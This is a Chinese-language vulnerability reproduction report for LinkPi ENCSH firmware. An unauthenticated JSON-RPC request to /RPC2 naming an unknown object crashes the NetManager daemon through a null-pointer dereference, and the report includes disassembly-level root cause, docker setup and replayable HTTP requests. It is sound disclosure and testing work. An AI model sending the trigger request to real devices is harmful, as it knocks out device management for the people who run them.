# VULN-jsonrpc-null-deref-netmanager-dos —— LinkPi ENCSH 20260930 JSON-RPC daemon 空指针解引用（`/RPC2` 未认证请求未知对象 → `/link/bin/NetManager` SIGSEGV，管理面 DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENCSH（HI3521DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:362e488dc7f3b71244d1c1f06135935d33e8d3219161a313ebf4d8db543b4f67`）
- 组件：`/link/bin/NetManager`（ARM32 Qt/自研 `JsonRPCServer`，nginx `/RPC2` 反代 127.0.0.1:6002）
- 根因：
  - `/usr/lib/libLinkBase.so.1.0.0`（ARM32 EABI5，uClibc，sha256 `5768db33564fcdfbaf61f5bed27120d1c71249327c5e777733370745d3406bf9`，与 ENC1 20260930 同一构建）的 `JsonRPCServer::call`（ENCSH 地址 0x3078c）把 method 拆成 `object.function`；`0x30998` `QMapData<QString,QObject*>::findNode` 查 object，`0x3099c` `cmp r0,#0`、`0x309a8` `beq 0x3112c`（找不到 object）→ 走「插入默认值」分支：`0x311c8` `createNode` 插入该未知 object 名，value 为 **NULL `QObject*`**（`0x31214` `movne r3,#0`、`0x31218` `strne r3,[r5,#0x10]`、`0x3121c` `strne r3,[sp,#0x94]`）→ `0x309ac` `ldr r0,[sp,#0x94]`（= NULL）→ `0x309b0` `ldr r3,[r0]` **空指针解引用 → SIGSEGV**。
  - nginx `web.conf` 把 `/RPC2` 反代到 127.0.0.1:6002 且不做鉴权。
  - ENCSH 有 `/link/bin/Monitor`，既有条目 `VULN-jsonrpc-null-deref-dos` 走 `/RPC6`→Monitor；本条是同一定义的 NetManager 入口（`/RPC2`→`/link/bin/NetManager`，两 daemon 链接同一个 `libLinkBase.so.1.0.0`），两条并列。
- 触发：未认证 `POST /RPC2`，JSON-RPC method 为未登记的 object 前缀（如 `rpcz_<hex>.no_such_method`）→ `/link/bin/NetManager` 崩溃；之后请求返回 502。
- 可观察现象（实测）：
  - 基线：`POST /RPC2` `net.getState` → HTTP 200 JSON-RPC result（`gw: eth0`，NetManager 注册了 `net` 对象）。
  - 对照：`net.no_such_function_zz`（已知 object `net`、未知 function）→ HTTP 200 `{"result": null}`，daemon 存活。
  - 触发：`rpcz_fdac1b31.no_such_method` → HTTP 502 Bad Gateway；再次 `net.getState` 仍 502（daemon 已退出）。
  - 对照：`GET /dashboard.php` 触发前后均 302 `/login.php`（nginx + php-fpm 不受影响）。
- 证据：`evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap`（80 帧，sha256 `619e27a8a5a28eedf71cd8fd46f6d764855d015d56c7827981db8d6789f4ffb2`）、`poc/VULN-jsonrpc-null-deref-netmanager-dos.py`、本报告
- 估计严重度：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H）

## 2. 前置条件与边界

- 前置条件：目标 daemon 必须处于运行状态（真实固件 `/link/shell/init.sh` 拉起 `/link/bin/NetManager &`，
  `app.sh` 的 `default_programs` 也保留它）。本实验镜像（`entry.sh` 只启动 php-fpm 与 nginx）没有自动拉起任何 daemon，
  因此**在实验容器内按固件启动方式手工启动它**（不改镜像、不加特权、不发布新端口）：
  `docker exec -d linkpi_encsh_20260930 sh -c '. /etc/profile; /qemu-arm-static /link/bin/NetManager > /tmp/netmgr.log 2>&1'`。
- 边界（如实记录，影响定级）：真实设备上 `app.sh` 的 `start_monitor` 循环每 3 秒会拉起被杀掉的 daemon，
  单次请求造成的是「一次进程崩溃 + 约 3 秒以上的 RPC 不可用窗口」；持续 DoS 需要攻击者反复发请求。
  实验容器 `entry.sh` 未运行 `app.sh`，本次实测中 NetManager 保持死亡（502 持续）。
- 不覆盖：其他 RPC 后端（`/RPC`→6001 Encoder、`/RPC3`→6003 PortCtrl、`/RPC4`→6004 mqtt、`/RPC5`→7010 PTZ、
  `/RPC6`→7020 Monitor（见 `VULN-jsonrpc-null-deref-dos`）、`/RPC7`→7030 OLED、`/RPC8`→7040 Logger）未逐个做崩溃实测。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- 固件/镜像（本轮 ENCSH 实测环境）：
  - 固件 `rootfs-encsh-20260930.zip`（70,549,671 字节，HTTP 200，Last-Modified 2026-10-10），
    zip sha256 `9b45e5eba7bb44c863fb6fd0531a0cf48f7640f98906feb50932f6f3a9221004`；
    `rootfs.img`（UBI，85,037,056 字节）sha256 `f8b107ea895dc92630fae13fc7b84715d28929e38af6e6c1561cfeb8aa5dd5c2`；
    解包出 UBIFS 卷 `476251872/ubifs`（`ubireader_extract_files` + `tools/fix_perms.py` 还 inode 权限）。
  - 镜像 `linkpi-encsh:20260930`，digest
    `sha256:362e488dc7f3b71244d1c1f06135935d33e8d3219161a313ebf4d8db543b4f67`；
    `docker run -itdP` 只发布 80/tcp（宿主机随机端口，本轮为 58031）；nginx/1.22.1、PHP/8.0.28。
- ENCSH 平台（与 ENC1 20260930 逐文件对比）：
  - 芯片 **HI3521DV100**（ENC1 为 HI3520DV400）；`/link/webflex` 全部 PHP、`/link/shell/*` 脚本、
    `/usr/nginx/conf/*`、`/usr/php/etc/*` 与 ENC1 20260930 **逐字节一致**（sha256 比对无差异）；
    BusyBox 1.20.2、PHP 8.0.28、nginx/1.22.1 + nginx-http-flv-module 1.2.4。
  - 本条依赖的文件：`/link/bin/NetManager`（816,644 字节）、`/usr/lib/libLinkBase.so.1.0.0`
    （324,276 字节，sha256 `5768db33…`；同 ENC1 20260930 构建，与 ENCS1/ENC1V3/DP01 的 `5ad6d924…` 不同）、
    `/usr/nginx/conf/web.conf` 的 `location /RPC2 { proxy_pass http://127.0.0.1:6002/RPC; }`。
  - ENCSH 的 `/link` 目录没有 `script`，与本条无关。
- **与 ENC1 20260930 的差异**（迁移对照用）：
  1. 芯片 HI3521DV100；rootfs 为 UBI/UBIFS（ENC1 同为 UBI，但板级配置/文件集合不同）；
  2. `/link/webflex`、`/link/shell` 与 ENC1 逐字节一致 → Web 层与 RPC 入口根因原样存在；
  3. `libLinkBase.so.1.0.0` 与 ENC1 同构建（5768db…，`JsonRPCServer::call` 0x3078c，空指针解引用 0x309b0），
     与 ENCS1/ENC1V3/DP01/UVC2 的 `5ad6d924…`（0x2e054/0x2e260）不是同一构建 → 端点地址按 ENCSH 这份库核对；
  4. ENCSH 有 `/link/bin/Monitor`，既有条目 `VULN-jsonrpc-null-deref-dos` 走 `/RPC6`→Monitor。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）。

- 本轮改动：无镜像改动；用 `docker exec` 按固件方式启动 `/link/bin/NetManager`（`. /etc/profile; /qemu-arm-static /link/bin/NetManager`），
  不改镜像、不加特权、不发布新端口。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_encsh_20260930 linkpi-encsh:20260930
PORT=$(docker port linkpi_encsh_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_encsh_20260930 sh -c '. /etc/profile; /qemu-arm-static /link/bin/NetManager > /tmp/netmgr.log 2>&1'
# 等 /RPC2 net.getState 返回 200 后再运行 PoC
bash $KIT/scripts/repro-verify.sh poc/VULN-jsonrpc-null-deref-netmanager-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-jsonrpc-null-deref-netmanager-dos \
    --capture-port "$PORT" --iface lo0 --timeout 180 --project . --force --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 6 | `POST /RPC2` | 200 | 3425 |
| 20 | `POST /RPC2` | 200 | 58 |
| 33 | `GET /dashboard.php` | 302 |  |
| 46 | `POST /RPC2` | 502 | 157 |
| 60 | `POST /RPC2` | 502 | 157 |
| 73 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：基线：未认证 `POST /RPC2` `net.getState` → HTTP 200（NetManager 存活，JSON-RPC 正常应答）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-734bf279beb032b1ff117309
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Server: nginx/1.22.1
Content-Type: application/json
Content-Length: 3425
Connection: close

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": {
        "gw": "eth0",
        "interface": {
            "erspan0": {
                "dev": "erspan0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
                "mac": "",
                "mask": "",
                "rx": 0,
                "tx": 0,
                "type": "other"
            },
            "eth0": {
                "dev": "eth0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": true,
                "mac": "7a4e6a4962ed",
                "mask": "",
                "rx": 3,
                "tx": 10,
                "type": "other"
            },
            "gre0": {
                "dev": "gre0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
                "mac": "",
                "mask": "",
                "rx": 0,
                "tx": 0,
                "type": "other"
            },
            "gretap0": {
                "dev": "gretap0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
                "mac": "",
                "mask": "",
                "rx": 0,
                "tx": 0,
                "type": "other"
            },
            "ip6_vti0": {
                "dev": "ip6_vti0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
                "mac": "",
                "mask": "",
                "rx": 0,
                "tx": 0,
                "type": "other"
            },
            "ip6gre0": {
                "dev": "ip6gre0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
                "mac": "",
                "mask": "",
                "rx": 0,
                "tx": 0,
                "type": "other"
            },
            "ip6tnl0": {
                "dev": "ip6tnl0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
                "mac": "",
                "mask": "",
                "rx": 0,
                "tx": 0,
                "type": "other"
            },
            "ip_vti0": {
                "dev": "ip_vti0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
                "mac": "",
                "mask": "",
                "rx": 0,
                "tx": 0,
                "type": "other"
            },
            "tunl0": {
                "dev": "tunl0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
                "mac": "",
                "mask": "",
                "rx": 0,
                "tx": 0,
                "type": "other"
            }
        }
    }
}
```

### 第 2 步：对照：`POST /RPC2` 已注册对象 + 未知函数 `net.no_such_function_zz` → HTTP 200（分发器对未知函数正常返回，不崩）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 78
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-734bf279beb032b1ff117309
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.no_such_function_zz", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Server: nginx/1.22.1
Content-Type: application/json
Content-Length: 58
Connection: close

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": null
}
```

### 第 3 步：对照：`GET /dashboard.php` → 302 `/login.php`（Web UI 有会话门）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-734bf279beb032b1ff117309
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Server: nginx/1.22.1
Content-Type: text/html; charset=UTF-8
X-Powered-By: PHP/8.0.28
Set-Cookie: PHPSESSID=a7d15f6db9bd81dc31e4ef92e225e5e7; path=/
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Location: /login.php
```

### 第 4 步：触发：未认证 `POST /RPC2`，方法名的对象前缀是未注册对象 `rpcz_<hex>.no_such_method` → 502（`/link/bin/NetManager` 在 `JsonRPCServer::call` 空指针崩溃（0x309b0 `ldr r3,[r0]`））

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 83
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-734bf279beb032b1ff117309
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "rpcz_fdac1b31.no_such_method", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Server: nginx/1.22.1
Content-Type: text/html
Content-Length: 157
Connection: close

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 5 步：复核：`POST /RPC2` `net.getState` 再请求 → 502（daemon 未恢复；容器内未运行 app.sh 守护循环）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-734bf279beb032b1ff117309
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Server: nginx/1.22.1
Content-Type: text/html
Content-Length: 157
Connection: close

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 6 步：对照：触发后 `GET /dashboard.php` 仍 302（nginx + php-fpm 不受影响，只有 RPC daemon 退出）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-734bf279beb032b1ff117309
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Server: nginx/1.22.1
Content-Type: text/html; charset=UTF-8
X-Powered-By: PHP/8.0.28
Set-Cookie: PHPSESSID=80efac2ae3ca525907d4116183d0959c; path=/
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Location: /login.php
```

## 5. 判定依据（证据）

- `evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap`：**80 帧**；sha256 `619e27a8a5a28eedf71cd8fd46f6d764855d015d56c7827981db8d6789f4ffb2`
- nonce：`RV-734bf279beb032b1ff117309`（MANIFEST 同名；PCAP 原始字节出现 **6** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 58031`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `baseline: POST /RPC2 net.getState -> HTTP 200 JSON-RPC result (daemon alive): HTTP 200 body[:100]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": {\n        "gw": "eth0",\n        "interface": {\n  '` |
| PASS | `control: POST /RPC2 net.no_such_function_zz -> HTTP 200 JSON-RPC result (known object, no crash): HTTP 200 body[:120]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": null\n}\n'` |
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `trigger: POST /RPC2 method rpcz_fdac1b31.no_such_method -> backend gone (HTTP 502): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `verify: repeat net.getState after trigger -> still 502 (daemon crashed): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1。

## 6. 对照与判定标准

见 §5 检查项表：对照组（已知对象 + 未知函数 200 不崩、触发前后 `/dashboard.php` 302）+ 触发（未知对象名 → 502）+ 复核（基线方法再请求仍 502，说明 daemon 已退出而非偶发超时）。HTTP 200 不单独作为成功依据。

## 7. 没测 / 未成功的部分（如实边界）

- 其他 RPC 后端（Encoder/PortCtrl/mqtt/PTZ/Monitor/OLED/Logger）未逐个做崩溃实测。
- 真机 `app.sh` 的 `start_monitor` 循环每 3 秒拉起 NetManager 造成的恢复窗口未实测。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- 同交付 Monitor 入口：`/Users/xuan/SEC/chat/linkpi_encsh_20260930/REPORT-VULN-jsonrpc-null-deref-dos.md`
- 同构建（`libLinkBase.so.1.0.0` 5768db33…）ARM32 参考：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-jsonrpc-null-deref-netmanager-dos.md`
- aarch64 参考：`/Users/xuan/SEC/chat/linkpi_enc2v2_ss528_20260930/REPORT-VULN-jsonrpc-null-deref-netmanager-dos.md`
- 固件内文件：`/usr/lib/libLinkBase.so.1.0.0`、`/link/bin/NetManager`、`/usr/nginx/conf/web.conf`（`location /RPC2`）
